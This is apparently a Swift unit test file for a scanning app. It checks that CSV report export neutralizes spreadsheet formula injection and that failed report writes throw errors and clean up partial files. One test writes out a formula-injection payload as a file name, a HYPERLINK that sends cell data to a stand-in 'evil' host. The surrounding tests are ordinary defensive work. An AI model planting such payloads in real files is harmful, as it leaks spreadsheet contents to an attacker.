// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: Apache-2.0

import XCTest
@testable import FerretScan

/// Guards CSV export against spreadsheet formula injection (CWE-1236): a scanned
/// file name reaches the report verbatim, so a file literally named
/// `=HYPERLINK(...)` must be neutralized (prefixed with a single quote) rather
/// than emitted as a live formula. Parity with Android's
/// ReportBuilderTest.csvNeutralizesFormulaInjection.
final class ReportGeneratorTests: XCTestCase {

    private func finding() -> Finding {
        Finding(type: "SECRET", validator: "secrets", confidence: .high,
                confidenceScore: 95, line: 3, masked: "••••••",
                matchText: "", rationale: "", verdict: "uncertain", ordinal: 0)
    }

    private func csvContents(fileName: String) throws -> String {
        let file = FileFindings(path: "/tmp/\(fileName)", name: fileName,
                                incomplete: false, error: "", findings: [finding()])
        let url = try ReportGenerator.generateCSV(folderName: "Test",
                                                  findingsByPath: ["/tmp/\(fileName)": file])
        defer { try? FileManager.default.removeItem(at: url) }
        return try String(contentsOf: url, encoding: .utf8)
    }

    /// Reports go into their own directory, so hardening them never touches the
    /// temp directory the rest of the app shares.
    func testReportIsWrittenToTheDedicatedDirectory() throws {
        let url = try ReportGenerator.generateCSV(folderName: "Test", findingsByPath: [:])
        defer { try? FileManager.default.removeItem(at: url) }
        XCTAssertEqual(url.deletingLastPathComponent().standardizedFileURL,
                       ReportGenerator.reportsDirectory().standardizedFileURL)
        XCTAssertNotEqual(url.deletingLastPathComponent().standardizedFileURL,
                          FileManager.default.temporaryDirectory.standardizedFileURL)
        XCTAssertTrue(FileManager.default.fileExists(atPath: url.path))
    }

    func testCSVNeutralizesFormulaInjectionInFileName() throws {
        let payload = "=HYPERLINK(\"http://evil/?x\"&A1,\"open\")"
        let csv = try csvContents(fileName: payload)
        // The cell must be quoted and prefixed with ' so no leading =/+/-/@ can
        // start a formula. The raw "=HYPERLINK cell must NOT appear unguarded.
        XCTAssertTrue(csv.contains("\"'=HYPERLINK"),
                      "formula-triggering file name must be prefixed with a quote; got:\n\(csv)")
        XCTAssertFalse(csv.contains("\"=HYPERLINK"),
                       "a cell must never begin with a bare =; got:\n\(csv)")
    }

    func testCSVGuardsAllFormulaTriggerCharacters() throws {
        for trigger in ["=", "+", "-", "@"] {
            let csv = try csvContents(fileName: "\(trigger)cmd")
            XCTAssertTrue(csv.contains("\"'\(trigger)cmd\""),
                          "file name starting with \(trigger) must be neutralized; got:\n\(csv)")
        }
    }

    func testCSVLeavesOrdinaryFileNameUnprefixed() throws {
        let csv = try csvContents(fileName: "report.txt")
        XCTAssertTrue(csv.contains("\"report.txt\""), "ordinary names must not be altered")
        XCTAssertFalse(csv.contains("'report.txt"), "ordinary names must not get a quote prefix")
    }
}

/// A report URL must name a file that exists. Both writers used to swallow the
/// write error (`try? … write`) and return the URL anyway, so a full disk or an
/// unwritable temp directory handed the share sheet a path to nothing and the
/// export failed silently. `items` now throws `ReportWriteError` instead, and a
/// `.both` export that fails halfway leaves no file behind.
@MainActor
final class ReportWriteFailureTests: XCTestCase {

    private var scratch: URL!

    override func setUpWithError() throws {
        scratch = FileManager.default.temporaryDirectory
            .appendingPathComponent("report-write-tests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: scratch, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try? FileManager.default.removeItem(at: scratch)
    }

    /// A "directory" that is really a path under a regular file. Every write into it
    /// fails (ENOTDIR) for any user, including root, so the test does not depend on
    /// permissions the simulator or CI runner might ignore.
    private func unwritableDirectory() throws -> URL {
        let blocker = scratch.appendingPathComponent("not-a-directory")
        try Data("x".utf8).write(to: blocker)
        return blocker.appendingPathComponent("reports", isDirectory: true)
    }

    private func export(_ format: ReportFormat, into directory: URL) throws -> [URL] {
        try ReportGenerator.items(format: format, folderName: "Test", documents: [],
                                  findingsByPath: [:], sensitivity: .everything,
                                  listingNotice: nil, directory: directory)
            .compactMap { $0 as? URL }
    }

    private func writeError(_ body: () throws -> Void, file: StaticString = #filePath,
                            line: UInt = #line) -> ReportWriteError? {
        var caught: ReportWriteError?
        XCTAssertThrowsError(try body(), "expected ReportWriteError", file: file, line: line) {
            caught = $0 as? ReportWriteError
            XCTAssertNotNil(caught, "threw \(type(of: $0)) instead of ReportWriteError",
                            file: file, line: line)
        }
        return caught
    }

    func testPDFExportThrowsInsteadOfReturningAMissingFile() throws {
        let dir = try unwritableDirectory()
        let error = writeError { _ = try export(.pdf, into: dir) }
        XCTAssertEqual(error?.artifact, .pdf)
        XCTAssertEqual(error?.title, "Couldn’t create the PDF report")
    }

    func testCSVExportThrowsInsteadOfReturningAMissingFile() throws {
        let dir = try unwritableDirectory()
        let error = writeError { _ = try export(.csv, into: dir) }
        XCTAssertEqual(error?.artifact, .csv)
        // Foundation names the failure; the alert passes that reason on.
        XCTAssertNotNil(error?.reason, "the CSV writer gets a Foundation error and must keep its text")
        XCTAssertTrue(error?.message.hasSuffix("try again.") ?? false)
    }

    /// `.both` is one export. When the CSV fails after the PDF was written, the PDF
    /// must be removed again, so the caller never shares half an export and nothing
    /// lingers in the reports directory after the alert.
    func testBothExportRemovesThePDFWhenTheCSVFails() throws {
        // A directory sitting exactly where the CSV would go makes only that write fail.
        let csvPath = scratch.appendingPathComponent("\(ReportGenerator.reportPrefix)Test.csv")
        try FileManager.default.createDirectory(at: csvPath, withIntermediateDirectories: false)
        let pdfPath = scratch.appendingPathComponent("\(ReportGenerator.reportPrefix)Test.pdf")

        let error = writeError { _ = try export(.both, into: scratch) }
        XCTAssertEqual(error?.artifact, .csv, "the PDF side has nothing in its way")
        XCTAssertFalse(FileManager.default.fileExists(atPath: pdfPath.path),
                       "the PDF written before the CSV failed must be cleaned up")
        let reports = try FileManager.default.contentsOfDirectory(atPath: scratch.path)
            .filter { $0.hasPrefix(ReportGenerator.reportPrefix) }
        XCTAssertEqual(reports, [csvPath.lastPathComponent], "only the test's blocker may remain")
    }

    func testSuccessfulExportReturnsOnlyFilesThatExist() throws {
        let urls = try export(.both, into: scratch)
        XCTAssertEqual(urls.map(\.pathExtension), ["pdf", "csv"], "PDF first, then CSV, as before")
        for url in urls {
            XCTAssertTrue(FileManager.default.fileExists(atPath: url.path), "\(url.lastPathComponent) missing")
        }
    }

    /// The view layer normalizes whatever `items` threw; its own error passes through.
    func testErrorNormalizationKeepsTheArtifact() {
        let own = ReportWriteError(.pdf, underlying: nil)
        XCTAssertEqual(ReportWriteError(own), own)
        XCTAssertEqual(own.message, "No report was created. Check the free storage on this device and try again.")

        let foreign = ReportWriteError(NSError(domain: "test", code: 1,
                                               userInfo: [NSLocalizedDescriptionKey: "disk full"]))
        XCTAssertNil(foreign.artifact)
        XCTAssertEqual(foreign.title, "Couldn’t create the report")
        XCTAssertTrue(foreign.message.hasPrefix("disk full\n\n"))
    }
}
